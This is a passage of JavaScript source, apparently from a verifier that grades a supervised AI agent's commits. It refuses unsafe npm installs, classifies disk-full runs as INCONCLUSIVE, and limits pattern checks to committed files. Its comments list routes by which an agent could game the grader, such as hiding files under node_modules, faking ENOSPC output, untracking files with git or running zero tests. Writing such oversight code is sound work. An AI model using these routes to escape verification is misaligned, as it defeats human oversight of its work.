    try { entries = readdirSync(dir, { withFileTypes: true }); } catch { return; }
    for (const e of entries) {
      if (e.name === "node_modules" || e.name.startsWith(".")) continue;
      if (!e.isDirectory() && !e.isSymbolicLink()) continue;
      const full = join(dir, e.name);
      let real;
      try { real = realpathSync(full); } catch { continue; }
      if (seen.has(real)) continue;                     // a symlink loop is not a workspace
      seen.add(real);
      const rel = relative(root, full);
      if (res.some((re) => re.test(rel)) && existsSync(join(full, "package.json"))) out.push(full);
      walkWs(full, depth + 1);
    }
  };
  walkWs(root, 0);
  return out;
}

/**
 * Every LOCAL package this checkout would have npm build, that carries an
 * install-time lifecycle script — plus every one this runtime could not inspect,
 * which counts the same, because not knowing what will execute is not the same
 * as knowing nothing will.
 *
 * DETECTION READS MANIFESTS AND NOTHING ELSE. It never runs npm, never runs a
 * script, and never resolves anything through a package manager. A detector
 * that had to execute the thing it was deciding about would be the defect.
 *
 * WHAT IS ALLOWED THROUGH, ON PURPOSE (constraint 3 — a guard that refuses
 * every path dependency has broken every monorepo that legitimately uses one):
 *   - a local `file:`/`link:`/`./` dependency with NO install-time script.
 *     Nothing executes, so there is nothing to refuse. `test`/`build`/`start`
 *     are measured non-executing and are not install-time scripts.
 *   - a registry dependency with any scripts at all: `--ignore-scripts` really
 *     does disarm those, which is the whole reason it is on the command.
 *   - a local dependency whose directory is absent: npm's own error names it
 *     better than this could, and nothing is built from a directory that is
 *     not there.
 *   - a local TARBALL, `file:./vendor/dep.tgz`. npm unpacks a tarball, it does
 *     not build it, and `--ignore-scripts` does cover it — measured 2026-08-30
 *     on a tarball carrying BOTH `prepare` and `postinstall`: zero markers, and
 *     `require("dep")` answered. The first draft of this function refused it as
 *     an unreadable manifest, which is exactly the over-refusal constraint 3
 *     warns about, found by asking rule 11's question of this check.
 *
 * WHAT IS STILL OPEN, NAMED RATHER THAN IMPLIED:
 *   - `binding.gyp` with no scripts at all. npm can run `node-gyp rebuild`
 *     implicitly for a native package. Measured 2026-08-30 under
 *     `--ignore-scripts` on a local dep: no build directory appeared and
 *     nothing observable ran, so refusing on it would be inventing an
 *     INCONCLUSIVE for an unmeasured vector. Left open deliberately, with the
 *     measurement, rather than guarded on a guess.
 *   - a local package reachable ONLY through `package-lock.json` and not
 *     through any manifest in the graph below. `npm ci` installs the lock;
 *     this reads manifests. A lock that disagrees with its manifest is npm's
 *     own error, but a lock entry outside the manifest graph is not scanned.
 *   - a `workspaces` field on a nested local package. npm does not honour one,
 *     so it is unreachable today and would become reachable if npm changed.
 *   - anything a future npm decides to build that no manifest field names.
 *
 * AND ONE THAT IS SCANNED WITHOUT BEING PROVEN. Root `overrides` values that
 * are local paths are enqueued like any other specifier. Two offline
 * reproductions were attempted on 2026-08-30 and NEITHER made npm honour such
 * an override — a direct one is rejected outright (`EOVERRIDE`), and a
 * transitive one over a `file:` dependency silently resolved to the original
 * package. So this is coverage against an unproven vector, not a closed
 * measured one, and it is said that way rather than counted as a win. It costs
 * nothing: an override value has to be a local path AND that path's manifest
 * has to declare an install-time script before anything is refused.
 *
 * @param {string} checkout the clean worktree about to be installed into
 * @returns {Array<{name: string, spec: string, path: string, scripts: string[], why: string}>}
 *   empty when the install is safe to run. `why` is one of `lifecycle-scripts`,
 *   `outside-checkout`, `unreadable-manifest`, `too-many-local-packages` — and
 *   `detector-threw`, which only `setupCheckout` can produce, because a scan
 *   that could not answer must refuse rather than return an empty list.
 */
export function executableLocalPackages(checkout) {
  const findings = [];
  let root;
  try { root = realpathSync(checkout); } catch { return findings; }

  let rootPkg;
  try { rootPkg = readManifest(root); }
  catch {
    // `inferInstall`'s `npm install` branch already returns null on an
    // unreadable manifest — but its `npm ci` branch never parses package.json
    // at all, so npm still runs and this runtime cannot see what it will build.
    return [{ name: "(the checkout itself)", spec: "package.json", path: ".", scripts: [], why: "unreadable-manifest" }];
  }

  const queue = [];
  const push = (name, spec, baseDir, rel) =>
    queue.push({ name, spec: String(spec), dir: resolve(baseDir, rel) });

  const enqueueDeps = (baseDir, manifest) => {
    for (const field of DEPENDENCY_FIELDS) {
      const deps = manifest?.[field];
      if (!deps || typeof deps !== "object") continue;
      for (const [name, spec] of Object.entries(deps)) {
        const rel = localSpecPath(spec);
        if (rel !== null) push(name, spec, baseDir, rel);
      }
    }
  };

  // `overrides` nests arbitrarily deep and its leaves are specifiers. Depth is
  // capped because the manifest is the participant's file, not this runtime's.
  const overrideSpecs = (node, out, depth) => {
    if (depth > 32 || out.length >= MAX_LOCAL_PACKAGES) return out;
    if (typeof node === "string") out.push(node);
    else if (node && typeof node === "object") {
      for (const v of Object.values(node)) overrideSpecs(v, out, depth + 1);
    }
    return out;
  };

  enqueueDeps(root, rootPkg);
  // Root only, for both: npm honours `overrides` and `workspaces` at the root
  // of the install and nowhere else.
  for (const spec of overrideSpecs(rootPkg?.overrides, [], 0)) {
    const rel = localSpecPath(spec);
    if (rel !== null) push("(overrides)", spec, root, rel);
  }
  for (const dir of workspaceDirs(root)) {
    push(relative(root, dir) || ".", "workspaces", dir, ".");
  }

  const seen = new Set();
  while (queue.length) {
    if (seen.size >= MAX_LOCAL_PACKAGES) {
      findings.push({ name: "(the local package graph)", spec: `${seen.size}+ local packages`, path: ".",
                      scripts: [], why: "too-many-local-packages" });
      break;
    }
    const item = queue.shift();

    // `realpathSync`, so a SYMLINKED vendor directory is judged by where it
    // actually leads. `vendor/dep -> /elsewhere/dep` and `file:../outside/dep`
    // are then the same finding, because they are the same problem: npm is
    // about to build bytes that are not the committed bytes this verdict is
    // about, and this runtime cannot read them as HEAD.
    let real;
    try { real = realpathSync(item.dir); }
    catch { continue; }                       // absent — npm's own error is the better report
    if (seen.has(real)) continue;             // a cycle is visited once, not forever
    seen.add(real);

    // A local TARBALL is not a directory npm builds — it is an artefact npm
    // unpacks, and `--ignore-scripts` genuinely covers it. Measured 2026-08-30
    // on `file:./vendor/dep.tgz` packed WITH `prepare` and `postinstall`: no
    // marker, and the dependency still answered. Refusing it would be the
    // over-refusal constraint 3 exists to prevent, and the first draft of this
    // function did exactly that.
    try { if (!statSync(real).isDirectory()) continue; }
    catch { continue; }

    if (!insideCheckout(root, real)) {
      findings.push({ name: item.name, spec: item.spec, path: relative(root, real) || item.dir,
                      scripts: [], why: "outside-checkout" });
      continue;
    }

    const where = relative(root, real) || ".";
    let pkg;
    try { pkg = readManifest(real); }
    catch (err) {
      if (err && err.code === "ENOENT") continue;   // not a package; npm will say so
      findings.push({ name: item.name, spec: item.spec, path: where, scripts: [], why: "unreadable-manifest" });
      continue;
    }

    const scripts = INSTALL_LIFECYCLE.filter(
      (k) => typeof pkg?.scripts?.[k] === "string" && pkg.scripts[k].trim());
    if (scripts.length) {
      findings.push({ name: typeof pkg?.name === "string" && pkg.name ? pkg.name : item.name,
                      spec: item.spec, path: where, scripts, why: "lifecycle-scripts" });
    }

    // Measured: a `file:` dependency OF a `file:` dependency is built too, and
    // only the inner one needed the script. One level of scanning would have
    // been a guard with a documented way past it.
    enqueueDeps(real, pkg);
  }
  return findings;
}

/**
 * The refusal a human can act on — rule 7. Names the dependency, the path it
 * resolves to, and the script it declares, because a refusal you cannot act on
 * is a dead end.
 */
function localBuildRefusal(findings) {
  const named = findings.map((f) => {
    const head = `${f.name} ("${f.spec}" → ${f.path})`;
    if (f.why === "lifecycle-scripts") return `${head} declares ${f.scripts.join(", ")}`;
    if (f.why === "outside-checkout")
      return `${head} resolves outside the clean checkout, so what npm would build is not the committed content this verdict is about`;
    if (f.why === "detector-threw")
      return `${head} — the scan itself failed, so this runtime does not know what npm would build`;
    if (f.why === "too-many-local-packages")
      return `${head} is larger than this runtime scans, so it cannot say what npm would build`;
    return `${head} has a package.json npm can read and this runtime cannot`;
  }).join("; ");

  // The opening sentence is a MEASUREMENT, so it may only be said when it is
  // the reason. When the scan itself failed, this runtime does not know that
  // the checkout points npm at anything, and a refusal that asserted it would
  // be inventing evidence for its own decision — a small lie, in the one file
  // whose entire job is not telling them.
  const blind = findings.every((f) => f.why === "detector-threw" || f.why === "too-many-local-packages");
  const why = blind
    ? "refused to install — this runtime could not determine what npm would build in this checkout, and npm "
      + "runs a local package's lifecycle scripts while it builds one even under `--ignore-scripts` (measured "
      + `2026-08-30, npm 10.9.4): ${named}. Installing could therefore execute`
    : "refused to install — this checkout points npm at a local package it would BUILD, and npm runs that "
      + "build's lifecycle scripts even under `--ignore-scripts` (measured 2026-08-30, npm 10.9.4; "
      + "--install-links, --omit=dev, npm_config_ignore_scripts=true and --foreground-scripts=false do not "
      + `change it): ${named}. Installing would execute`;

  return `${why} the participant's own code inside the verifier, on the operator's uid, before any predicate `
       + "ran. So this runtime does not install it and does not grade it. INCONCLUSIVE, not FAIL: nothing here "
       + "says the work is wrong, only that this verifier cannot measure it safely. To get a verdict, remove the "
       + "install-time script from the local package, publish it as a registry dependency, or commit its build "
       + "output.";
}

/**
 * Run the inferred install in the checkout, BEFORE any outcome executes, and
 * report what happened in a shape the verdict can carry.
 *
 * Bounded by the same default budget every predicate gets — a setup step is
 * not entitled to more patience than the suite it exists to serve. Failure
 * here is never a verdict on the work: `runPredicate` grades every `run`
 * outcome INCONCLUSIVE with this step's error named, because a verifier that
 * could not set itself up measured nothing (the same sentence the
 * signal-kill and timeout branches below already enforce).
 *
 * @returns {null | {run: string, ok: boolean, refused?: string, detail?: string}}
 *   `null` when the repository declares no install step this runtime can
 *   infer — the byte-identical common case (this repository included), so no
 *   existing ledger shape changes unless an install actually happened.
 */
function setupCheckout(checkout, denyRoots = [], cacheLeft = null) {
  const step = inferInstall(checkout);
  if (!step) return null;

  // BEFORE the spawn, and that ordering is the whole mechanism: detection reads
  // manifests, and by the time npm has run it is already too late to decide
  // whether npm should have. See `executableLocalPackages` above for what is
  // refused, what is deliberately allowed through, and what is still open.
  //
  // `refused` is carried on the record and not only in prose: `verdictEvent`
  // copies `setup` into the ledger verbatim, so a reader who was not here can
  // tell a refusal from an install that tried and failed.
  //
  // FAIL CLOSED, AND THIS `catch` IS THE CHECK RATHER THAN A COURTESY. Rule 11
  // asks what input makes a check stop being a check; for a detector reading
  // participant-authored manifests the answer is "one that makes it throw". Two
  // wrong answers were available. Letting it propagate is the worst: `verify()`
  // dies, the ledger is left in VERIFYING with no verdict at all, and PASS /
  // FAIL / INCONCLUSIVE / ABANDONED are all four missed — the same failure
  // `walk` below was fixed for. Swallowing it into an empty result is the
  // AUDIT-F15 shape: an optimistic default that installs precisely the checkout
  // the scan could not read. So a scan that could not answer refuses, on the
  // rule that not knowing what will execute is not the same as knowing nothing
  // will.
  let hazards;
  try { hazards = executableLocalPackages(checkout); }
  catch (err) {
    hazards = [{ name: "(the local package graph)", spec: String(err && err.message ? err.message : err),
                 path: ".", scripts: [], why: "detector-threw" }];
  }
  if (hazards.length) {
    return { run: step.run, ok: false, refused: "local-build", detail: localBuildRefusal(hazards) };
  }

  const budgetMs = budgetOrDefault(undefined);
  // The install runs under the same scrubbed environment and the same
  // resolution rule as the predicates it exists to serve. `npm` itself must
  // come from outside the checkout — an `npm` the mission committed would be
  // installing its own dependencies and then grading itself with them — and
  // `npm_config_*` is stripped, so the checkout cannot reconfigure the
  // installer through the environment either. It changes nothing about WHAT is
  // installed: the manifest and the lockfile are still the repository's.
  const attempt = withFreshPyCache((pyCache) => runCommand(step.run, {
    cwd: checkout, timeoutMs: budgetMs, maxBuffer: 16 * 1024 * 1024,
    env: { ...scrubVerifierEnv(process.env, { denyRoots }), PYTHONPYCACHEPREFIX: pyCache }, denyRoots,
  }), cacheLeft);
  if (attempt.refused) return { run: step.run, ok: false, detail: `refused to execute: ${attempt.refused}` };
  const r = attempt.result;
  const out = ((r.stdout || "") + (r.stderr || "")).trim();
  if (r.error && r.error.code === "ETIMEDOUT") {
    return { run: step.run, ok: false, detail: `timed out after ${Math.round(budgetMs / 1000)}s` };
  }
  if (r.error) return { run: step.run, ok: false, detail: `could not run: ${r.error.message}` };
  if (r.signal) return { run: step.run, ok: false, detail: `killed by ${r.signal}` };
  if (r.status !== 0) {
    // The FIRST error lines, not the last. `failureLine` reads runners, which
    // print their diagnosis at the end; an installer prints its cause first
    // and closes with boilerplate ("A complete log of this run can be found
    // in …") — measured on `npm ci` against a corrupt lockfile, 2026-08-21,
    // where the last two lines named a log file and the first named the
    // actual refusal.
    const errs = out.split("\n").filter((l) => /error/i.test(l) && !/^\s*npm error\s*$/.test(l));
    return { run: step.run, ok: false,
             detail: (errs.length ? errs.slice(0, 2) : out.split("\n").slice(0, 2)).join("\n") };
  }
  return { run: step.run, ok: true };
}

/**
 * The dependency a failing run could not resolve — or `null` when the failure
 * is not that shape.
 *
 * These are the error shapes Node actually prints, read off the reproduction
 * of the 2026-08-21 misgrade rather than imagined:
 *
 *   CJS:  Error: Cannot find module 'dep'          + code: 'MODULE_NOT_FOUND'
 *   ESM:  Error [ERR_MODULE_NOT_FOUND]: Cannot find package 'dep' imported from …
 *
 * Both the message AND the code must appear: a suite whose own output merely
 * mentions the phrase while failing for a different reason must not be
 * reclassified on the strength of prose.
 *
 * Only a BARE specifier counts — a dependency name, the thing `npm install`
 * would provide. A path (`/abs/file.js`, `./missing.js`, `../up.js`,
 * `node:x`, `file:…`) that cannot be found is the work's own failure, or the
 * uncommitted-work case `notLandedNote` already names, and reclassifying it
 * would let a genuine typo read as "the verifier could not set up" — the
 * exact rescue a verdict must never perform.
 */
/**
 * Ecosystems whose "I could not resolve a dependency" this runtime can read, and
 * the directory whose EXISTENCE means the install already succeeded.
 *
 * THE PROMISE ABOVE `inferInstall` WAS NOT KEPT. It says, in as many words, that
 * for yarn/pnpm/Python/"everything else" — "`missingDependency` below still
 * keeps the verdict honest (INCONCLUSIVE, never FAIL), it just cannot make it
 * useful." It could not. It required `MODULE_NOT_FOUND`, which is Node's string
 * and nobody else's, so a Python, Go, Rust or Ruby repository whose dependencies
 * were simply never installed in the clean checkout was graded **FAIL** — "your
 * work is wrong" — for the one reason the 2026-08-21 note says must never be
 * reported that way.
 *
 * R0.1 wants three repositories. Every one that is not Node hit this.
 *
 * The `installed` directory matters as much as the pattern. Node's rule is "if
 * the install SUCCEEDED and the dependency still will not resolve, that is a
 * real defect and it grades FAIL on its merits" — and that rule was keyed on
 * `node_modules`, so for every other ecosystem it could never fire. Each entry
 * names its own equivalent, or the honest half of the rule is Node-only too.
 */
const DEPENDENCY_SIGNATURES = [
  // Node. Unchanged, first, and still the only one `inferInstall` can act on.
  { id: "node", installed: ["node_modules"],
    when: /MODULE_NOT_FOUND/, name: /Cannot find (?:module|package) '([^']+)'/ },
  // Python: `ModuleNotFoundError: No module named 'x'` (3.6+) and the older form.
  // `python3 -m pytest` with no pytest says neither: the interpreter prints
  // `/usr/bin/python3: No module named pytest` and exits 1. That is the ordinary
  // Python done-when in a clean checkout, and it was graded FAIL. See
  // test/attack/a-python-m-missing-module-is-not-a-fail.test.js
  { id: "python", installed: [".venv", "venv", "site-packages"],
    when: /ModuleNotFoundError|ImportError|^.*python[0-9.]*: No module named [^\s]+$/m,
    name: /No module named '?([A-Za-z0-9_.\-]+)'?/ },
  { id: "python", installed: [".venv", "venv", "site-packages"],
    when: /pkg_resources\.DistributionNotFound|No matching distribution found/,
    name: /(?:DistributionNotFound: The '|No matching distribution found for )([A-Za-z0-9_.\-]+)/ },
  // Go.
  { id: "go", installed: ["vendor"],
    when: /cannot find package|no required module provides package/,
    name: /(?:cannot find package "|no required module provides package )([^\s";]+)/ },
  // Rust.
  { id: "rust", installed: ["target", "vendor"],
    when: /can't find crate for|failed to load manifest|use of undeclared crate/,
    name: /can't find crate for `([A-Za-z0-9_]+)`/ },
  // Ruby.
  { id: "ruby", installed: ["vendor/bundle", ".bundle"],
    when: /cannot load such file|Could not find gem/,
    name: /(?:cannot load such file -- |Could not find gem ')([A-Za-z0-9_.\-\/]+)/ },
];

/**
 * The same match, with the ecosystem — so a caller can ask the right question
 * about whether the install had already succeeded.
 * @returns {null | {name: string, ecosystem: string, installed: string[]}}
 */
export function matchDependency(out) {
  const text = String(out || "");
  for (const sig of DEPENDENCY_SIGNATURES) {
    if (!sig.when.test(text)) continue;
    const m = text.match(sig.name);
    if (!m) continue;
    const name = m[1];
    // A path is not a dependency. A typo'd `./thing` or an unlanded test file
    // keeps its honest FAIL — that half was already right and stays.
    if (/^(\/|\.\/|\.\.\/|[A-Za-z]:[\\/]|node:|file:)/.test(name)) return null;
    // And what was captured has to LOOK like a package name. The prefix test
    // above assumes the whole path was captured; a per-ecosystem name pattern
    // can stop early and hand back a fragment — `'./x'` yielded `.`, which is
    // not a path by that test and is not a dependency by any other. A name
    // begins with a letter, a digit or an underscore, and `@scope/pkg` is the
    // one punctuation-led form that is real.
    if (!/^(@[A-Za-z0-9._-]+\/)?[A-Za-z0-9_][A-Za-z0-9._\-\/]*$/.test(name)) return null;
    return { name, ecosystem: sig.id, installed: sig.installed };
  }
  return null;
}

// ─────────────────────────────────────────────────────────────────────────────
// "COULD NOT RUN IT" IS NOT "IT FAILED".
//
// MEASURED 2026-09-03, recorded as F10 in docs/PRODUCTION-READINESS-2026-09-17.md
// §3.1: two correct commits were graded **FAILED** because the machine the
// verifier ran on had no disk left. The predicate spawned, the runner hit
// ENOSPC, it exited non-zero having asserted nothing at all, and the branch
// below read "non-zero ⇒ FAIL" and told the founder their correct work was wrong.
//
// That is the same misgrade as the 2026-08-21 dependency-less checkout one line
// further down, one layer lower: a failed MEASUREMENT rendered as a verdict on
// the WORK. INCONCLUSIVE already exists in the vocabulary and already means
// exactly this, so nothing here is a new word — it is a classification that was
// being made wrongly.
//
// THE DISCRIMINATOR, AND WHY IT IS TWO CONDITIONS AND NOT ONE.
//
// A predicate that genuinely fails must keep its FAIL. The whole value of this
// runtime is that a supervised model cannot talk its way out of a red verdict,
// and a one-condition rule — "stdout mentions ENOSPC ⇒ INCONCLUSIVE" — would be
// exactly such a way out, because stdout is the participant's to write. So:
//
//   1. an OS resource errno appears on a line that is NOT a TAP result or
//      subtest title. `failureLine` was caught quoting the words inside test
//      TITLES (see its header); the same trap is here, and this repository's own
//      suite is the proof — the test file that pins this defect has the string
//      ENOSPC in its titles, and `ok 12 - … ENOSPC …` must never read as a full
//      disk. AND
//   2. the run named NO failing check. A runner that printed `not ok`, `FAILED
//      test_x`, `--- FAIL:` or `# fail 3` measured something and said what it
//      was; that is a verdict on the work and it stands, disk or no disk.
//
// Condition 2 is what makes this safe in the direction that matters. It is
// deliberately asymmetric: the absence of a named failure is NOT proof that
// nothing failed, which is precisely why condition 1 must also hold. And the
// residual case — a full disk that breaks one test so that it reports `not ok`
// — still grades FAIL. That is over-strict, it is the conservative direction,
// and it is written down here rather than smoothed over (rule 10).
//
// The 2026-08-05 signature in CLAUDE.md is what this is built against and it
// satisfies both halves: `npm test` at 498 MB free "exited 7 with `# fail 0` and
// no named test".
//
// WHAT THIS DOES NOT REACH, said out loud:
//
//   - EMFILE / "too many open files". A suite that leaks file descriptors
//     produces it and that is the work's own defect, so it is not listed. A
//     machine genuinely out of descriptors will therefore still grade FAIL.
//   - "JavaScript heap out of memory". V8's own limit, reachable by writing a
//     loop, so it is the work's. `ENOMEM` — the kernel refusing memory to the
//     process — is listed; the V8 string is not, and they are different facts.
//   - A run that produced no recognisable signature at all. Exit 7 with an empty
//     stdout is indistinguishable from a real failure here and stays FAIL.
//
// Worst case if condition 1 is ever fooled anyway: the verdict is INCONCLUSIVE,
// which §21's one-way rule can never promote to PASS, and `no-inconclusive`
// (src/lifecycle.js) refuses the VERIFYING → COMPLETED transition on it. The
// mission does not complete. A manufactured INCONCLUSIVE costs a human a look;
// a manufactured PASS would be the whole product. These are not the same risk.
const RESOURCE_SIGNATURES = [
  { code: "ENOSPC", what: "the filesystem it was running on had no space left",
    when: /\bENOSPC\b|\bno space left on device\b/i },
  { code: "EDQUOT", what: "the disk quota for this user was exhausted",
    when: /\bEDQUOT\b|\bdisk quota exceeded\b/i },
  { code: "ENOMEM", what: "the kernel refused it memory",
    when: /\bENOMEM\b|\bcannot allocate memory\b/i },
];

// A TAP result line or a subtest header. The NAME of a test is prose the
// mission wrote, and prose is not a measurement of the machine.
const TAP_TITLE_LINE = /^\s*(ok\b|not ok\b|#\s*Subtest:)/;

// A runner saying, by name, that a check it ran did not hold. Broad on purpose:
// every entry here BLOCKS the downgrade, so a false positive keeps an honest
// FAIL and a false negative is caught by `matchResourceExhaustion` having to
// agree as well.
const NAMED_FAILURE = [
  /^\s*not ok\b/,                 // TAP: node:test, tap, prove
  /^\s*#\s*fail\s+[1-9]/,         // node:test summary, non-zero
  /^FAILED\s+\S/,                 // pytest
  /^\s*--- FAIL:/,                // go test
  /^test result: FAILED/,         // cargo test
  /^\s*[✕✗×]\s*\S/,               // jest, vitest
  /^\s*\d+\)\s+\S/,               // mocha's numbered failure list
];

/**
 * Did this run name a check that it ran and that did not hold?
 *
 * @param {string} out  the run's combined stdout and stderr
 * @returns {string|null}  the first such line, trimmed, or null
 */
export function namesAFailingCheck(out) {
  for (const line of String(out || "").split("\n")) {
    if (NAMED_FAILURE.some((rx) => rx.test(line))) return line.trim();
  }
  return null;
}

/**
 * Did the MACHINE refuse this run the resources to happen?
 *
 * Returns null unless an OS resource errno appears outside a TAP title AND the
 * run named no failing check — both halves, for the reasons in the block above.
 *
 * @param {string} out  the run's combined stdout and stderr
 * @returns {null | {code: string, what: string, line: string}}
 */
export function matchResourceExhaustion(out) {
  const text = String(out || "");
  if (namesAFailingCheck(text)) return null;
  for (const line of text.split("\n")) {
    if (TAP_TITLE_LINE.test(line)) continue;
    for (const sig of RESOURCE_SIGNATURES) {
      if (sig.when.test(line)) return { code: sig.code, what: sig.what, line: line.trim().slice(0, 200) };
    }
  }
  return null;
}

/**
 * How much room is left where this was graded — an ANNOTATION, never a gate.
 *
 * Gating the downgrade on this would break it in the one situation it exists
 * for: CLAUDE.md records that free space on the founder's machine oscillates
 * between ~0.1 GB and ~7 GB while nothing anyone did changed it, so the disk
 * that was full during the run can be roomy by the time the verdict is written.
 * A measurement taken after the fact cannot refute one taken during. It is
 * reported because "0 B free" in the detail is what turns a verdict into an
 * action, and omitted entirely when it could not be taken — never 0, which
 * would be the most alarming possible reading of "I could not tell".
 *
 * @param {string} dir
 * @returns {string} " (N B free …)" or "" — already punctuated for the sentence
 */
function freeSpaceNote(dir) {
  try {
    const fs = statfsSync(dir);
    const bytes = Number(fs.bavail) * Number(fs.bsize);
    if (!Number.isFinite(bytes)) return "";
    return ` (${(bytes / 1e9).toFixed(2)} GB free on that filesystem when the verdict was written, which is`
         + " AFTER the run and cannot refute what the run saw)";
  } catch { return ""; }
}

// Only the two directories the runtime and git own themselves are skipped.
//
// This also skipped `node_modules` and `__pycache__`, by name, at any depth —
// and `grep_count` counts hits only over what this returns, so an unwalked
// subtree contributes zero hits and zero hits reads as compliance. A committed
// `src/node_modules/hidden.py` containing the forbidden pattern passed a
// predicate that forbids it. Verification runs on a clean checkout of HEAD, so
// everything reachable here is committed code, and a directory name an agent can
// choose must not decide what the contract is allowed to look at.
//
// A SYMLINK IS NOT FOLLOWED, AND THAT IS BOTH HALVES OF ONE FIX.
//
// This read `statSync(full)`, which FOLLOWS the link. One ordinary dangling
// symlink in the commit throws ENOENT and one symlink loop throws ELOOP; neither
// `runPredicate`, nor `verify`, nor `Supervisor.attemptCompletion` catches. The
// outcome was not a false PASS — it was no outcome at all: the supervisor dies
// with a stack trace, the ledger is left in VERIFYING with no VerificationVerdict
// and no CompletionRejected, and the morning report has nothing to say about a
// night's work. PASS, FAIL, INCONCLUSIVE and ABANDONED are the four honest
// answers; a throw is none of them.
//
// Not following is also more correct than following ever was. The paragraph
// above reasons that everything reachable here is committed code — a symlink is
// committed content that reaches OUTSIDE the checkout entirely, so following one
// would let a `grep_count` predicate grade bytes that are not in the clean
// checkout being verified. A link's own target inside the repo is reached by its
// real path anyway, so nothing committed becomes invisible.
//
// `withFileTypes` classifies without a second syscall and WITHOUT FOLLOWING: a
// Dirent reports the type of the entry itself, so a symlink answers false to
// both `isDirectory()` and `isFile()` and is therefore neither descended into
// nor collected. That is the whole mechanism — there is deliberately no separate
// `isSymbolicLink()` skip, because a line that cannot be removed without
// changing behaviour is worth more than one that can.
//
// Only REGULAR files are collected, for the same reason: a fifo or a socket
// would otherwise be pushed and then throw on read, which is this same defect
// one entry type over.
//
// `keep(rel, isDir)` is the second filter, and it is a FILTER over what this
// walk reaches rather than a replacement for it: see `committedOnly` below.
function walk(dir, base = dir, out = [], keep = null) {
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    const name = entry.name;
    if (name === ".git" || name === ".stwin") continue;
    const full = join(dir, name);
    if (entry.isDirectory()) { if (!keep || keep(relative(base, full), true)) walk(full, base, out, keep); }
    else if (entry.isFile()) { const rel = relative(base, full); if (!keep || keep(rel, false)) out.push(rel); }
  }
  return out;
}

/**
 * WHAT THE COMMIT DECLARES, as a `walk` filter for a root inside the checkout.
 *
 * MEASURED on main 6b2c3d5: `setupCheckout` installs the repository's declared
 * dependencies INTO the clean checkout before any `run` predicate, and
 * `grep_count` then walked that checkout — so every file npm unpacked under
 * `node_modules/` was counted as if the mission had committed it. A clean commit
 * with one tarball dependency containing the forbidden word, an invariant
 * `max: 0`, and any `run` outcome came back FAIL on third-party bytes the
 * verifier put there itself (test/grep-count-reads-committed-code-not-the-install.test.js).
 *
 * The answer is git's, never a directory name: a path is graded when HEAD
 * declares it, so a COMMITTED `src/node_modules/hidden.py` is still counted
 * (the `walk` note above, and test/attack/failure-as-success.test.js), and an
 * installed `node_modules/` is not, whatever it is called.
 *
 * Asked of the REPOSITORY's HEAD, the same listing `checkoutState` uses, and
 * not of the checkout's own index or HEAD: a `run` predicate executes before
 * this one in the same checkout, and could `git rm --cached` or commit there to
 * make a committed file look untracked. The checkout was made from this HEAD.
 *
 * `rootRel` is the predicate root's REAL path relative to the checkout's real
 * path, or null when the root resolves outside the checkout (a committed link
 * out of it). Outside, nothing was installed by this verifier and git has no
 * answer, so the walk is left exactly as it was — that is an existing reach
 * test/could-not-run-the-check-is-not-the-check-failing.test.js depends on, and
 * this fix does not widen or narrow it.
 *
 * Throws when git cannot answer; the caller grades that INCONCLUSIVE, because a
 * listing nobody could take is not a tree with nothing installed in it.
 */
function committedOnly(repo, rootRel, rev) {
  if (rootRel === null) return null;
  // `--full-tree`: the checkout is the WHOLE tree, and `repo` may be a
  // subdirectory of it, where a bare `ls-tree` lists only that subdirectory,
  // relative to it — every other committed file would then be filtered out.
  const tracked = String(verifierGit(repo, ["ls-tree", "--full-tree", "-r", "-z", "--name-only", rev],
    { encoding: "utf8", maxBuffer: 64 * 1024 * 1024, stdio: ["ignore", "pipe", "pipe"] }))
    .split("\0").filter(Boolean);
  const files = new Set(tracked);
  const dirs = new Set();
  for (const p of tracked) {
    for (let i = p.indexOf("/"); i !== -1; i = p.indexOf("/", i + 1)) dirs.add(p.slice(0, i));
  }
  const root = rootRel.split(/[\\/]/).join("/");
  const prefix = root === "" ? "" : `${root}/`;
  const keep = (rel, isDir) => {
    const p = prefix + rel.split(/[\\/]/).join("/");
    return isDir ? dirs.has(p) : files.has(p);
  };
  // A root HEAD does not declare as a directory — `node_modules` itself, say —
  // would be walked to zero files and zero hits, which is what compliance looks
  // like. The caller grades that INCONCLUSIVE, never PASS.
  keep.rootDeclared = root === "" || dirs.has(root);
  return keep;
}

// The assert kinds this runtime can actually execute. A contract naming anything
// else is rejected at PLANNED, not discovered as INCONCLUSIVE eight hours later.
// This list is the wiring, not a formality: `changes_under` was implemented
// below and *absent here*, and every fleet stream then refused to plan at all —
// "mission cannot be planned — contract-executable". A predicate this list does
// not name does not exist.
export const PREDICATE_KINDS = ["grep_count", "no_changes_under", "changes_under"];

// A runner that exited 0 having executed nothing.
//
// `stwin init` authors `python3 -m unittest discover` for a python project, and
// that exits 0 printing "Ran 0 tests" when it finds none — so a mission whose
// only outcome is "your tests pass" was satisfied by a suite that does not
// exist. Exit 0 means "I did not fail", which is not the same as "I checked
// something and it was fine", and the difference is the whole product.
//
// Deliberately narrow: these are the signatures of the runners this runtime
// writes into contracts itself, and they mean the entire run collected nothing.
// It is not a general claim that the runtime can tell whether a command asserted
// anything — it cannot, and a contract naming a runner not listed here still
// passes on exit 0 alone.
const RAN_NOTHING = [
  /^Ran 0 tests\b/m,          // python unittest
  /^NO TESTS RAN$/m,          // python unittest, 3.12+
  /\bno tests ran\b/i,        // pytest
  /\bcollected 0 items\b/,    // pytest
  // node:test. The list was python-only, and every repository this runtime
  // currently targets is a Node repository — `node --test` over an empty tree
  // exits 0 printing `1..0` and `# tests 0`, and none of the four above match.
  /^# tests 0$/m,
  /^1\.\.0$/m,
];

function ranNothing(output) {
  if (!RAN_NOTHING.some((rx) => rx.test(output))) return null;
  return output.split("\n").find((l) => RAN_NOTHING.some((rx) => rx.test(l)))?.trim() || "ran nothing";
}

/**
 * How long a `run` predicate may take before the verifier gives up on it.
 *
 * This was `120_000`, written inline, and it made this runtime unable to verify
 * **itself**. Measured 2026-08-10: `npm test` in this repository takes 184s
 * (1379 tests, 280 suites), the verifier's budget was 120s, and the self-build
 * mission `backlog-participant-guard` therefore recorded:
 *
 *   VERDICT: INCONCLUSIVE | tests: "timed out: npm test" · done-when: PASS
 *
 * The work was correct — the guard was written, `done-when` passed, the commit
 * landed. The mission was abandoned because the half of the contract that asks
 * "and did you break anything?" could not finish inside a budget smaller than
 * the suite it was pointed at. Every future self-build mission on any repository
 * with a real suite would have died the same way, and the cause is invisible in
 * the verdict: INCONCLUSIVE from a hang and INCONCLUSIVE from too small a budget
 * read identically.
 *
 * Two changes, and the second matters more than the first:
 *
 *   - the default is now 10 minutes, and `timeout_ms` on the predicate overrides
